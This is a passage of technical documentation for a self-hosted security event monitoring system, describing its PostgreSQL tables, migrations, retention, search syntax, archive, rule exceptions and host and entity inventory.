CREATE INDEX events_ts_idx         ON events (ts DESC, id DESC);
CREATE INDEX events_source_ts_idx  ON events (source, ts DESC);
CREATE INDEX events_host_ts_idx    ON events (host, ts DESC);
CREATE INDEX events_src_ip_ts_idx  ON events (src_ip, ts DESC);
CREATE INDEX events_user_ts_idx    ON events (user_name, ts DESC);
CREATE INDEX events_action_ts_idx  ON events (action, ts DESC);
CREATE INDEX events_message_fts    ON events USING gin (to_tsvector('simple', message));

CREATE TABLE alerts (
  id          uuid PRIMARY KEY,
  rule_id     text NOT NULL,
  rule_title  text NOT NULL,
  rule_type   text NOT NULL CHECK (rule_type IN ('sigma', 'correlation')),
  level       text NOT NULL CHECK (level IN ('informational', 'low', 'medium', 'high', 'critical')),
  status      text NOT NULL DEFAULT 'new' CHECK (status IN ('new', 'acknowledged', 'closed')),
  resolution  text CHECK (resolution IN ('true_positive', 'false_positive', 'benign')),
  note        text,
  dedup_key   text NOT NULL,
  group_key   text,
  host        text,
  techniques  text[] NOT NULL DEFAULT '{}',
  tactics     text[] NOT NULL DEFAULT '{}',
  entities    jsonb NOT NULL DEFAULT '{"ips":[],"users":[],"hosts":[]}'::jsonb,
  first_seen  timestamptz NOT NULL,
  last_seen   timestamptz NOT NULL,
  count       integer NOT NULL DEFAULT 1,
  author      text,
  rule_url    text,
  license     text,
  created_at  timestamptz NOT NULL DEFAULT now(),
  updated_at  timestamptz NOT NULL DEFAULT now()
);
CREATE INDEX alerts_last_seen_idx    ON alerts (last_seen DESC, id DESC);
CREATE INDEX alerts_status_level_idx ON alerts (status, level);
CREATE INDEX alerts_rule_idx         ON alerts (rule_id);
CREATE INDEX alerts_dedup_open_idx   ON alerts (dedup_key) WHERE status <> 'closed';
CREATE INDEX alerts_techniques_idx   ON alerts USING gin (techniques);
-- 035 (S55): when its rule matched for the last time, by the clock of the server (§7).
ALTER TABLE alerts ADD COLUMN matched_at timestamptz NOT NULL DEFAULT now();
CREATE INDEX alerts_matched_at_idx   ON alerts (matched_at DESC, id DESC);
-- 043 (S90): nobody was told of it, because an upload found it in what is old (§7.4).
ALTER TABLE alerts ADD COLUMN untold boolean NOT NULL DEFAULT false;

CREATE TABLE alert_events (
  alert_id  uuid NOT NULL REFERENCES alerts (id) ON DELETE CASCADE,
  event_id  uuid NOT NULL,
  PRIMARY KEY (alert_id, event_id)
);

CREATE TABLE rule_state (
  rule_id     text PRIMARY KEY,
  enabled     boolean NOT NULL,
  updated_at  timestamptz NOT NULL DEFAULT now()
);
```

Migration `010` (S19) divides `events` by day; how it is since then is in §8.5. Migration `009` (S18) replaces `events_host_ts_idx` with `events_host_lower_ts_idx ON events (lower(host), ts DESC)`: the search compares hosts without regard to case, which an index on `host` cannot answer (S18-04).

S6 adds `admin_sessions`, which S32 replaced with `sessions` (§8.13), `ingest_tokens` (SHA-256 of the secret, label, display prefix, created/last used/revoked timestamps and actors; migration 005 adds its scope, §8.2) and `audit_log` (time, actor, action, target, IP, `details` jsonb; `seq`, an identity column added by migration `003_audit-log-sequence.sql`, orders the rows) in migration `002_auth-sessions-tokens-audit.sql`. Integration tests create a throwaway schema per run and drop it afterwards.

### 8.1 Organizations, streams and the checkpoint (S12, migration 004)

```sql
CREATE TABLE tenants (
  id          uuid PRIMARY KEY,
  slug        text NOT NULL UNIQUE,
  name        text NOT NULL,
  created_at  timestamptz NOT NULL DEFAULT now()
);  -- one row: 00000000-0000-7000-8000-000000000001, 'default'

CREATE TABLE ingest_streams (
  id             uuid PRIMARY KEY,
  tenant_id      uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  kind           text NOT NULL CHECK (kind IN ('token', 'upload', 'cli', 'collector', 'connector',
                                              'demo')),    -- migration 034
  token_id       uuid REFERENCES ingest_tokens (id),  -- null for INGEST_TOKEN and for kinds without a token
  source         text NOT NULL,
  host           text NOT NULL,                       -- the request's host (IngestContext.host)
  first_seen_at  timestamptz NOT NULL DEFAULT now(),
  last_seen_at   timestamptz NOT NULL DEFAULT now(),
  last_event_ts  timestamptz,
  accepted       bigint NOT NULL DEFAULT 0,
  rejected       bigint NOT NULL DEFAULT 0,
  late           bigint NOT NULL DEFAULT 0,
  arrivals       jsonb                                -- what it sends, with the last day of each (S29, migration 018)
);
CREATE UNIQUE INDEX ingest_streams_path_idx
  ON ingest_streams (tenant_id, kind, token_id, source, host) NULLS NOT DISTINCT;

ALTER TABLE events ADD COLUMN stream_id uuid;          -- null for events stored before S12

CREATE TABLE detector_checkpoints (
  tenant_id      uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  name           text NOT NULL DEFAULT 'live',
  position       uuid,                 -- id of the last event handed to the reorder buffer
  state          bytea NOT NULL,       -- gzip of the JSON snapshot (§6.3)
  state_version  integer NOT NULL,
  updated_at     timestamptz NOT NULL DEFAULT now(),
  PRIMARY KEY (tenant_id, name)
);
```

- **Organizations.** Centinela has one organization until S38. The column arrives early because adding it late means migrating every table and reviewing every query: every table created from migration 004 on has `tenant_id`, and its unique keys start with it. `packages/shared` exports the id of the default organization as `DEFAULT_TENANT_ID`. Migration 010 (S19) added it to the tables that existed before (`events`, `alerts`, `alert_events`, `rule_state`, `ingest_tokens`, `audit_log`, `admin_sessions`); of their keys only that of `rule_state` had to change, since the others are ids or hashes. `events` has no foreign key for it, as it has none for its stream: a check on every event stored would say nothing its stream does not. Until S38 no code path reads or writes another organization: `tenant_id` is a column, not yet a security boundary, and nothing may present it as one.
- **Streams.** A stream is one delivery path: who sent the events, for which source and host. A row is created on first use, and its counters and last signal are updated once per ingest call, after its events are stored; a failure there is logged and does not fail the call (S16-R15). `events.stream_id` answers "which credential delivered this event", which is what an analyst needs after a token is found compromised, and it tells the server's events from the command line's when a checkpoint is restored. `token_id` is null until S11 passes the token of a request to the pipeline.
- **What it sends** (`arrivals`, S29, §5.11) is `{"windows_sysmon windows||dns_query": "2026-12-23"}`: by feed and logsource of the rules, the last day by the server's clock. Each is written once a day, so most calls do not touch it, and there are as many as the logsources that the rules of the repository ask for. Null means that the stream has sent nothing since migration 018.
- `host` is a query parameter, so the holder of a token chooses how many rows it creates: a token may own at most 1,000 streams, and the request that would create one more is `403`. Since S11 the router passes the id of the stored token that authenticated the request, so the bound counts per token; `INGEST_TOKEN` has no row, its streams have a null `token_id` and share one bound.

### 8.2 Token scope (S11, migration 005)

```sql
ALTER TABLE ingest_tokens
  ADD COLUMN allowed_sources text[] NOT NULL DEFAULT '{}',   -- source types; empty: every source
  ADD COLUMN allowed_hosts   text[] NOT NULL DEFAULT '{}';   -- lower-cased host names or prefixes ending in *; empty: every host
```

Tokens created before the migration have empty lists and keep working. `INGEST_TOKEN` is never scoped. How the scope is checked is in §9.

### 8.3 Hosts (S14, migration 006)

```sql
CREATE TABLE hosts (
  tenant_id             uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  name                  text NOT NULL,
  silent_after_seconds  integer DEFAULT 86400     -- null: the host comes and goes and is never silent
                        CHECK (silent_after_seconds IS NULL OR silent_after_seconds BETWEEN 60 AND 31536000),
  note                  text CHECK (note IS NULL OR length(note) <= 1000),
  created_at            timestamptz NOT NULL DEFAULT now(),
  updated_at            timestamptz NOT NULL DEFAULT now(),
  -- migration 039 (S67)
  retired_at            timestamptz,              -- when somebody said that it is not going to send any more
  retired_by            text,                     -- and who; both or neither
  expected_since        timestamptz,              -- when it was added again after that
  PRIMARY KEY (tenant_id, name)
);
-- and alerts.rule_type also accepts 'system' (§7.1)
```

`hosts` holds what an analyst states about a machine. What Centinela observes comes from `ingest_streams` grouped by host, leaving out the `upload` and `cli` streams (an old file uploaded today is not the machine sending; the last day of `npm run demo` is in streams of kind `demo`, which are shown as if it were, and which a restart does not evaluate again): the source types, the first and last signal, the newest event time, the lines refused, and the events of the last 24 hours, counted by arrival through the event id (ids are UUIDv7 from the server's clock, so the primary key finds them). A host is listed when it is declared, seen, or both (`declared`); a host only seen has the default limit of a day. A row is named by the host a shipper's requests give (`host=`), not by the host each event names: a Fluent Bit host (§2.5) is the machine itself, and a sender of the syslog collector (§2.4) is its `host`, with every event it forwarded counted under that name. A sender that stands for several machines (a network in `match` and a `hosts` list, like `linux-servers` in `collector.example.yml`) is therefore one row, and `centinela-host-silent` calls it silent only when none of its machines sends; a machine that must be watched on its own needs a sender of its own, like `fw-01` there (S14-18). `lagSeconds` is the last signal minus the newest event time. `linesRejected` counts the stream's `rejected` lines, which includes events naming another host than the token allows: a name typed differently from the one in the machine's logs shows up there.

Status (`HostStatus`): `retired` when somebody retired it and it has not sent since, `waiting` before the first signal, `silent` when the last signal is older than `silent_after_seconds`, `ok` otherwise or with no limit. The list returns at most 1,000 hosts by name; the monitor reads every host without the counts of the last 24 hours. `awaited` has the source types that the valid tokens of that host alone name and of which no stream has ever come (S68): what was chosen when it was added, and is in another place or is not written. A token for any source, or for more than one host, says nothing about what to wait for.

**Retiring a host** (S67, `POST /api/hosts/:name/retire`). A machine that was taken away, or whose owner stopped trying Centinela, would be silent for ever. An administrator says so, and in one transaction every token whose scope is exactly that host is revoked, whoever made it; the device goes from the list of the collector (§8.25); and the host is `retired`, which no monitor, summary or page of health counts as silent. Nothing that it sent is deleted: its events leave with their day, and nobody can use this to make evidence go. What else could send in its name is only told, because revoking it would silence others: the tokens that it has sent with and that serve more hosts, `INGEST_TOKEN`, and the connector of that name. So a host that sends again is a host again, with the status that it would have, and `retiredAt` still says when somebody thought that it was gone. For a minute that does not count: a request that was on its way when the token was revoked is not the machine coming back. Adding it again, or adding the device, takes the word back, and until its first signal it is `waiting`: its last one is of before, and an alert that says that it went silent would be about the past. One that never sent anything is taken out with `DELETE` and leaves nothing.

Going down from migration 039 leaves the hosts that were retired without a limit, so the version before does not say that they went silent. Going down from migration 006 deletes the `system` alerts, which cannot outlive their type, and drops `hosts`. The `host.create` and `host.update` rows of `audit_log` stay: the audit log is never rewritten. A version from before S14 refuses to list a page of the audit log that holds an action it does not know, so after that rollback its audit log can be read only filtered by action. From S14 on the reader takes any action name (`storedAuditActionSchema` in `packages/shared`): `GET /api/audit` returns the entry and the dashboard shows the action as it is stored, so a later rollback leaves the log readable. Writing an entry and the `action` filter still take only `AUDIT_ACTIONS` (S14-R10).

### 8.4 Connectors (S17, migrations 007 and 008)

```sql
CREATE TABLE connectors (
  tenant_id        uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001' REFERENCES tenants (id),
  id               uuid NOT NULL,
  kind             text NOT NULL CHECK (kind IN ('m365')),
  name             text NOT NULL CHECK (name ~ '^[a-z0-9][a-z0-9._-]{0,63}$'),
  settings         jsonb NOT NULL,           -- the kind's settings, validated on every read
  credentials      bytea NOT NULL CHECK (octet_length(credentials) BETWEEN 30 AND 8192),  -- sealed (§2.6)
  enabled          boolean NOT NULL DEFAULT true,
  position         jsonb,                    -- the kind's position; null before the first run
  last_run_at      timestamptz,
  last_success_at  timestamptz,
  last_error_code  text,
  last_error       text CHECK (last_error IS NULL OR length(last_error) <= 500),
  last_error_at    timestamptz,
  failures         integer NOT NULL DEFAULT 0 CHECK (failures >= 0),
  next_run_at      timestamptz,              -- null: due now
  created_at       timestamptz NOT NULL DEFAULT now(),
  updated_at       timestamptz NOT NULL DEFAULT now(),
  PRIMARY KEY (tenant_id, id),
  UNIQUE (tenant_id, name)
);
```

`position` is written only in the transaction that stores the events it covers, or alone when a chunk stores none (§2.6). A connector deleted while it runs makes that write find no row, which rolls the chunk back and ends the run. Rows are read back through zod (settings, kind, error code), and the position by the kind before use: a position that does not validate stops the connector with an error rather than starting over. A row whose kind or settings do not validate is skipped by the scheduler, which says so once, and `GET /api/connectors` lists it apart, by what names it, so that it can be removed (S17-R16, §9). An installation keeps at most 20 connectors. The events a connector stored stay when it is deleted, with their stream.

```sql
CREATE TABLE connector_records (              -- migration 008 (S17-R15)
  tenant_id     uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001',
  connector_id  uuid NOT NULL,
  record_id     uuid NOT NULL,               -- the record's `Id`, a GUID in Microsoft 365's schema
  stored_at     timestamptz NOT NULL,
  PRIMARY KEY (tenant_id, connector_id, record_id),
  FOREIGN KEY (tenant_id, connector_id) REFERENCES connectors (tenant_id, id) ON DELETE CASCADE
);
CREATE INDEX connector_records_stored_at_idx ON connector_records (tenant_id, connector_id, stored_at);
```

`connector_records` holds the id of every record a connector stored, so that a record the feed repeats is stored once (§2.6). A row is written in the transaction that stores the record's event and the position, and a successful run removes the rows older than nine days: Microsoft keeps content for seven, and how long after a record it can repeat it is not documented, so a repeat later than that is stored again. The rows go with their connector; one removed and added again starts without them and reads the last day again.

Going down from migration 008 drops `connector_records` and nothing else: a version from before it stores a record again when the feed repeats it. Going down from 007 drops `connectors`, with every sealed secret and every position, and leaves events, streams and the `connector.*` rows of `audit_log`, which an older version lists as stored actions (S14-R10). It does not leave events that version can read: the reader of stored events checks `source` against the sources it knows (`eventFromRow`), so in a version from before S17 a page of events that holds a Microsoft 365 event answers `400` whole, as does that event on its own (S17-R17; shown in this version with an event of a source it does not know), and the detector's reading of stored events when the server starts goes through the same reader. The same holds for every session that added a source, back to the version before it. The events are intact and are read again by a version that knows their source.

### 8.5 Events by day (S19, migration 010)

```sql
CREATE TABLE events (
  id uuid NOT NULL,
  ts timestamptz NOT NULL,
  -- ... the columns of §8, and stream_id (§8.1) ...
  tenant_id uuid NOT NULL DEFAULT '00000000-0000-7000-8000-000000000001',
  PRIMARY KEY (ts, id)
) PARTITION BY RANGE (ts);
CREATE INDEX events_id_idx ON events (id);
-- and by address, by user and by words (§8.7); the others of §8 are gone

CREATE TABLE events_20261222 PARTITION OF events
  FOR VALUES FROM ('2026-12-22T00:00:00Z') TO ('2026-12-23T00:00:00Z');
CREATE TABLE events_other PARTITION OF events DEFAULT;
```

`events` is one table for each UTC day of `ts`, the time of the event. The rest of the server reads and writes `events` as before; only `packages/server/src/db/event-days.ts` knows the days.

- **Searches read the days of their range,** the newest first, and stop when the page is full: the primary key gives each day in the order of the event list. So every query on `events` bounds `ts` when it can. One by id alone reads the index of every day, which is right for a single event and wrong for a list: the events of an alert are looked for between the alert's first and last times, with a margin (`eventsForAlert`).
- **Which days have a table.** The server makes today's and the next two when it starts and every ten minutes. An event of another day makes its own before it is stored (`createEventDays`), if the day is at most 35 days old and not past the retention: the logs a new host had kept, the last days a connector reads. Everything else goes to `events_other`: events older than that, or dated further ahead, and those of a day whose table could not be made because a long search held `events` for more than three seconds. They are found like any other, and move into their day if it gets a table later. Storing an event never depends on its day.
- **Retention** (`packages/server/src/retention.ts`). Every ten minutes the server removes the days that ended more than `EVENT_RETENTION_DAYS` ago, and then the oldest while all of them take more than `EVENT_RETENTION_GB`. Without either, events are never removed. Yesterday and today always stay. What is in `events_other` leaves when it arrived longer ago than the days kept. Nothing is removed in the first ten minutes after a start, and the log says at the start which days would go: without an archive (§8.8), a removed day does not come back. When everything from before today would leave at once, because the server was stopped for longer than the retention or its clock jumped, it stays until the server has had three days in a row, so a wrong clock does not erase the history.
- **An alert keeps its events.** Removing a day moves the events an alert holds to `events_other`, where they stay as long as the alert does. The rest goes with the table, whose disk is given back at once.
- **A day that ended has its indexes rebuilt** (S20b). An index that is filled event by event leaves its pages part empty, and built from all the events at once it takes a third less. Every ten minutes the server does it for one day, the newest that ended more than two hours ago, with `REINDEX TABLE CONCURRENTLY`: the day is read and written meanwhile, and a day of 70,000 events takes a few seconds. The comment of the day's table says that it is done, and with how many events, because a day that grows a fifth afterwards is done again. When the server stops, it stops it in PostgreSQL too. What that leaves halfway serves nothing, and the next time removes it.
- **Its events are counted too** (S53), so that the numbers of a month do not go over all of them (§8.23).
- **It is written down.** Each day removed is a row in the audit log, in the same transaction: action `events.expire`, no actor, the day as target, and how many events left, how many stay, the disk and the reason (`age`, `size`, or `restored` for a day that had been brought back, §8.8).
- **Ids only grow.** An id begins with the millisecond it was made, so ids say when an event arrived, which `ts` does not: the counts of §8.3, the detector's position (§6.3) and the retention of `events_other` read it. When the server starts, new ids go on after the newest one stored, also if its clock was set back meanwhile (S12-R09). They do not follow one more than a day ahead of the clock, which comes from a clock that was wrong; the log then says how far behind the clock is.
- **PostgreSQL's lock table.** A search with no range takes a lock on every day and each of its indexes, six a day, from a table made for `max_locks_per_transaction` (64) by the number of connections. Past three months of days, ten searches at once can fill it, and then any statement fails, storing events included. The server says so with the value to set, at the start and when days come back from the archive; `docker-compose.yml` sets 512, enough for two years.
- **PostgreSQL's shared memory** (S18-06). With tens of millions of events PostgreSQL divides a search among several processes, which share what they find in `/dev/shm`. A container has 64 MB there, and the Overview asks for seven things at once: with 31 million events it failed with `could not resize shared memory segment`. `docker-compose.yml` gives it 256 MB, room for all the processes that PostgreSQL uses at once with its default settings.

Going down from migration 010 copies every event back into one table, as going up divided them, and drops the days and the column of the organization from the tables of before migration 004.

### 8.6 Each value once (S19b, migration 011)

```sql
ALTER TABLE events
  ADD COLUMN fields_version smallint,  -- null: `fields` is whole, as every event stored before
  ADD COLUMN fields_absent  text[];    -- names the rules would add and the event did not have
```

A parser gives an event the same value under several names, so that a rule finds it whichever one it asks for: the address of a web request is `c-ip`, `source.ip` and `source.address`, and the column `src_ip` besides. Until S19b all of them were stored, and `fields` was the largest part of a row. Now `packages/server/src/db/event-fields.ts` leaves out, when an event is stored, the names whose value comes from another, and puts them back when it is read. Parsers, rules, the API and the dashboard see every name, as before.

- **The rules** are a table: a name, the field or column it comes from, and how (`same`, `text` and `number` for a whole number written either way, `lower`, and `base` for what follows the last slash). What the log itself said stays, and the names that were made from it go. There are 53, each for the sources where it holds.
- **They cannot lose anything.** A name is left out only when its rule gives the very value it has. If a rule would add a name the event does not have, the name is written in `fields_absent`. An IPv6 address, which PostgreSQL may write in another way, is never taken from its column.
- **They have a version,** and each event says which it was stored with. A version does not change once it is released: a better set of rules is another one, and the old one stays to read what was stored with it.
- **Version 2 writes names as codes.** Every event of a kind repeats the same names, and they were half as long as the values in a web log and longer than them in an event of Windows. `NAMES` is a list of 287, those the parsers give most, and a name is stored as a `~` and its place in the list, in base 16: `Image` is `~d`. A name that is not in the list is stored as it is, and an event with a name of its own that begins with `~` is stored with version 1. The rules are those of version 1.
- **A database holds events of every version,** because the ones there are do not change when the server is updated: they leave with their days. A search asks for a field under each of the names it can have.
- **SQL by hand** reads the names with `named_fields`: `named_fields(fields, fields_version)->>'Image'`. It has to know which one is stored: `Image` finds a program and `process.executable` does not. For a value that is in a column, ask the column.

Going down from migration 014 writes the names back in place of their codes, and from migration 011 puts back the ones that were left out, with the same rules in SQL. An older version run without going down refuses to read events of a version it does not know.

### 8.7 Searching events (S20, migrations 012 and 013)

What a person types in the search box is what `q` takes in the API. `packages/shared/src/search.ts` reads it into a tree, on the server and also in the dashboard, which colours the box with it and points at a mistake before asking.

| Written | Finds |
| --- | --- |
| `failed root` | events that say both, in any place: the line, the host, the user, the address, the port or the value of a field. Text is found from where a word begins: `fail` finds `failed`, and `ailed` does not |
| `"authentication failure"` | text with spaces, as it is; two quotes together are one |
| `*katz*`, `web-0?` | `*` is any text, also none, and `?` is one character |
| `user:root`, `"Logon Type":10` | the value is exactly that one; case does not count |
| `user:(root or admin)`, `host:web-*` | a list, and a value that looks like something |
| `sc-status>=500` | compared as a number: `<`, `<=`, `>`, `>=` |
| `ip:10.20.0.0/16` | an address of a network, also in a field: `DestinationIp:10.20.0.0/16` |
| `user:*`, `not user:*` | the event has that field, or does not |
| `a b`, `a or b`, `not a`, `(a or b) c` | `not` goes first, then what is side by side (or joined by `and`), then `or` |

- **Names.** `host`, `user`, `ip`, `port`, `action`, `outcome`, `category`, `source` and `message` are the columns, and any other name is a field with the name an event shows. When a log has a field of its own called like a column, as FortiGate's `action`, either of the two serves. A name that is not stored because another one gives it (§8.6) is found all the same: `event-field-sql.ts` makes the SQL from the same table of rules.
- **Logs are full of colons and parentheses,** so what is not clearly a field is text. `http://203.0.113.9/a`, `C:\Windows`, `10:22:33`, `fe80::1` and `pam_unix(sshd:auth)` need no quotes.
- **Its limits** are 1,000 characters, 64 words and values, and 32 parentheses inside one another. A mistake is a `400` that says what is wrong and in which character.

**Two conditions, one exact and one for the index.** `search-sql.ts` writes what was asked, which is the only thing that decides, and beside it what an index can answer and every event that was asked for meets: the words it must have, or a field with its value. So an index makes a search fast and never makes it miss an event. A search that no index helps, like `*katz*` or `sc-bytes>5000`, reads the events of its period, the newest first.

```sql
CREATE INDEX events_words ON events USING gin (event_words(source, host, ..., message, fields));
```

`event_words` gives the words of everything an event says, and it replaces `events_message_fts`, which only had the line.

- **Letters and digits are all that stays together,** because PostgreSQL's own parser would keep `web-01`, `/a/b.php` and `a@b.c` in one piece and drop `<tags>`, and then a word that is there would not be found.
- **A small number does not tell one event from another:** `10` is in half of them. So a value with no letter and no number of four digits, which is also how an address is written, is there a second time with the name of its field: `LogonType=10`, `DestinationIp=10.0.0.5`. The fields of a web log are left out of that, because their words serve.
- **An event of ASCII alone is divided in words without the parser,** by replacing its marks with spaces, in half of the time. The two agree on every word but one that begins like a number with an exponent (`1e5abc`), and there a search asks for how it begins.
- **Of a longer word, the first 200 letters are there** (S69-09, migration 040). PostgreSQL has none of more than 2,046 bytes, and a search asks only for how a long one begins.

- **The filters of the API** by source, host, action and outcome go by the same index since S20b: what they ask for is among the words of the event. Those columns had an index each until migration 014.
- **Which way is shorter** (`event-search.ts`, S20-13). A search looks first at the newest thousand events of its period and counts how many it finds. If they fill the page, the events are read from the newest, with the exact condition alone. If they do not, they come through the index, over a part of the period that grows back from its end until the page is full. PostgreSQL does not choose between the two: it goes by how common it believes each word to be, and of a rare word it only knows that it is not a common one. The values of the fields go the same way. The chart needs all the events and not the newest, so it looks at some in twenty places of the period, and leaves the index out when three of every four are of the search.
- **What a search may take of the database** (`search-reader.ts`): 20 seconds for all of its statements (`422` past that, with what to do), four at the same moment and forty waiting (`503` with `Retry-After` past that), and nothing once whoever asked has left: closing the page or typing something else stops its statement. Storing events uses the same ten connections, and this leaves it six.
- **PostgreSQL's JIT is off** for the server's connections. Compiling a plan with a part for each day of a month took four times as long as running it.
- **The values of a field** (`GET /api/events/values`) are counted in the 100,000 newest events that a search finds, and the answer says when those are not all.
- **A file** (`GET /api/events/export`) takes the 100,000 newest and its name says when there were more. It is written as it is read. In CSV a cell that a spreadsheet would run as a formula (`=`, `+`, `-`, `@`, a tab or a line break first) gets an apostrophe in front, and so does one of those marks after a semicolon, a tab or a line break inside a value, where a spreadsheet that divides cells by semicolons would begin another cell; NDJSON has every field of each event, as it is. Taking one is a row in the audit log, with the search and how many events left.
- **Saved searches** (`saved_searches`, 200 at most) belong to everyone who uses the dashboard and hold what to look for, not when. Saving and removing one are rows in the audit log.

### 8.8 The archive (S22, migration 016)

With `EVENT_ARCHIVE_DIR`, a day that the retention removes is first written to a file in that folder, and comes back when somebody asks for it. Without it there is no archive, and what leaves is gone. `packages/server/src/archive/` does both.

```text
events-2026-09-23.1.ndjson.gz    the events of the day, one JSON object per line
events-2026-09-23.1.json         what that file is: day, part, events, bytes and SHA-256
```

```sql
CREATE TABLE event_archives (   -- one row for each file
  day date NOT NULL, part integer NOT NULL,
  events bigint NOT NULL, bytes bigint NOT NULL, sha256 text NOT NULL,
  stored_bytes bigint NOT NULL, -- what they took in the database
  archived_at timestamptz NOT NULL
);
CREATE TABLE event_restores (   -- one row for each day somebody asked back
  day date NOT NULL,
  state text NOT NULL,          -- waiting, restoring, restored or failed
  problem text,                 -- why it failed
  keep_days smallint NOT NULL,  -- how long it stays once it is back
  keep_until timestamptz, events bigint
);
```

- **Any tool can read a file.** A line is the event as `GET /api/events` gives it, with every name of its fields (§8.6), and the stream it came from: `zcat events-2026-09-23.1.ndjson.gz | jq .message`. The manifest beside it has the number of the format, which is 1.
- **The file first, then the day.** The events are read some at a time, with nothing held, and written under another name. Once the file is whole and on the disk it gets its own, and one transaction counts the events of the day again, notes the file and drops the table. If the day got more events meanwhile it stays, the file goes, and the next run tries again. So whatever happens to the server, and at any moment, an event is in the database or in a file that the database knows.
- **What cannot be written stays in the database.** With the folder missing, full or closed to the server no day leaves, whatever the policy says. The log and the Events page say it, and after an hour an alert does (§7.1). A day with an event that cannot be read stays too, and the others leave.
- **An empty folder is not the archive.** That is what a disk leaves in its place when it is not mounted, and what is written there is lost when it is. So the last file that was noted has to be in the folder before another one is written.
- **A day can have more than one file.** Its events that arrive once it left go to `events_other` (§8.5), and to a file of their own when they leave from there: `events-2026-09-23.2.ndjson.gz`. An event can be in two files, and counts once when they come back.
- **A day comes back whole and to its place,** so searches, counts, rules over the history (§5.7) and alerts find its events like any other. The days that were asked for come one after another, the newest first. Each file is checked against its SHA-256 before any of it is used, and each line has to be an event of that day. Since the S18-S31 review the bytes that are loaded are the ones that are compared, in one reading, so a file cannot be changed between the two; only a regular file is read, opened without following a link, and a file is written new, never through a link or into one that was there; two files that tell the same event in two ways are refused; and of an event that the database already has, the database's copy stays. They are loaded in a table that nobody reads, `loading_20260923`, with its indexes built at the end. Then one transaction puts it in its place, with the events of that day that the database had. When what fails is not about the files of a day, as a disk that is full or a database that goes away, those behind it do not come either, and the page says so. Whoever stops it, or closes the server, stops it in PostgreSQL too, and a server that was killed begins the day again.
- **The policy is not about the days that are back.** They do not count for `EVENT_RETENTION_GB` nor leave by their age. They leave when their time is over, or before if somebody lets them go. One that did not change leaves at once, because its files have it. One that got more events is written whole again, and the new file takes the place of the others.
- **The folder says what it has.** The server reads the manifests when it starts and notes the files that the database does not know. So an archive can go to another machine, or be read after the database was lost. If the folder is not ready then, it looks again every ten minutes.
- **It is written down.** `events.expire` says `archived: true`. Asking for days and letting them go are rows too, `events.restore` and `events.release`, with who did it and which days.

Going down from migration 016 leaves the files where they are, and going up again notes them. The days that are back stay in the database and leave with the retention.

### 8.9 Exceptions (S26, migration 017)

```sql
CREATE TABLE rule_exceptions (
  tenant_id uuid NOT NULL, id uuid NOT NULL, -- together, the primary key
  rule_id text,                 -- null when it is for every rule
  conditions jsonb NOT NULL,    -- [{ "field", "kind", "values" }], checked with zod when it is read
  reason text NOT NULL,
  created_by text NOT NULL, created_at timestamptz NOT NULL,
  until timestamptz NOT NULL,   -- by the time of the events
  ended_by text, ended_at timestamptz, -- when somebody ended it before
  left_out bigint NOT NULL DEFAULT 0, last_left_out timestamptz
);
ALTER TABLE rule_state ADD COLUMN level text;   -- null is the one of the author
ALTER TABLE hunts ADD COLUMN left_out bigint NOT NULL DEFAULT 0;
```

No row is ever deleted, and only the reason, the end and the numbers change (S26-08). At most 500 are in force at the same time. The engine also has those whose time is over, for the events that arrive late, but not the ones that somebody ended. One that asks for something this version does not know, because a newer one wrote it, leaves out nothing and is not shown, and the log names it.

Going down from migration 017 brings back the alerts that they left out, for what happens from then on. The rows of the audit log stay.

### 8.10 Rules written in the dashboard (S30, migration 019)

```sql
CREATE TABLE own_rules (
  tenant_id uuid NOT NULL, rule_id text NOT NULL, -- in lower case
  version integer NOT NULL,     -- 1, 2, 3...; with the two before, the primary key
  source text,                  -- the YAML as somebody wrote it; null: it was deleted then
  written_by text NOT NULL, written_at timestamptz NOT NULL
);
```

One row for each text that a rule has had, and the last one is the rule. No row is ever changed or deleted, so what a rule looked for when it raised an alert can always be known. Two changes at the same moment ask for the same version, and the primary key lets one in. A rule with the id of one that was deleted goes on from its last version. At most 500 are there at the same time, of 60,000 characters each and 1,000,000 all together, and what is written in a day has a limit too (§5.12).

Whether it is on and its level are in `rule_state`, as for any other. Going down from migration 019 leaves an installation without these rules. Their alerts stay, and the rows of the audit log too.

### 8.11 The inventory (S28, migration 020)

```sql
CREATE TABLE entities (
  tenant_id uuid NOT NULL, kind text NOT NULL,   -- 'host', 'user' or 'address'
  key text NOT NULL,                             -- the name in lower case; with the two before, the primary key
  name text NOT NULL,                            -- as it was first written
  importance text NOT NULL DEFAULT 'normal', owner text, note text,
  known_since timestamptz, last_seen timestamptz, seen_by text,  -- null: it was never seen
  stated_by text, stated_at timestamptz                          -- null: nobody said anything of it
);
```

A row is there because Ámbar received something of it or because somebody spoke of it. An address only for the second: there are too many, and an alert or a search finds them.

- **What is noted** (`db/entity-directory.ts`). After each delivery, its hosts, and the users of the events that prove that the account exists: the outcome is `success` and it is not what a web server writes as the user of a request (`context/seen.ts`). It is the pipeline's last step and no event waits for it. If it fails, the log says so, the events are stored and the names are noted the next time.
- **Accounts that are nobody.** Those that every machine has are not noted, nor those that Windows makes for one session (S82): OpenSSH has one for each connection, before anybody gets in, so whoever knocks would fill what a host can bring. Anybody can call an account of theirs like those, and the domain tells: Windows puts its own in names with a space (`VIRTUAL USERS`, `Window Manager`), which those of computers and domains do not have, and the account of a computer (`WS-0142$`) is never of the computer itself. One that is, `support$` of `WS-0142`, is noted. Only a Windows makes an account for a session, so in the log of anything else one that is called so is somebody's: `sshd_1` of a Linux is noted (after-0.4.4 review, R03). A Linux has no account of a computer either, and there `support$` is noted too (S91).
- **By the server's clock.** `known_since` and `last_seen` are when a delivery arrived and never what a log says. A name is written once an hour at most, and in between it costs a look in memory. It is *new* for a week, if the inventory is itself older than that.
- **Its limits.** One host brings 5,000 names and all of them 50,000. Nothing leaves to make room, so names made up by whoever controls a host hide none of the ones that were there. The log and the page say which host it is. A name that nobody spoke of is forgotten 400 days after it was last seen.
- **What somebody says of it** is its importance, who answers for it and a note, for 20,000 names at most. Each change is a row in the audit log (`entity.update`), and a file that goes in is one row (`entity.import`).
- **As a file** (`context/inventory-file.ts`). CSV with a row of titles, in English or in Spanish. It goes in whole or not at all, and before that it says what it would change. The file that the inventory gives goes back in as it is: the row of an account that is called like those of every machine, which the inventory has when somebody made one (S82, S91), is passed over while it says nothing of it, and refused when it does (whole-version review).

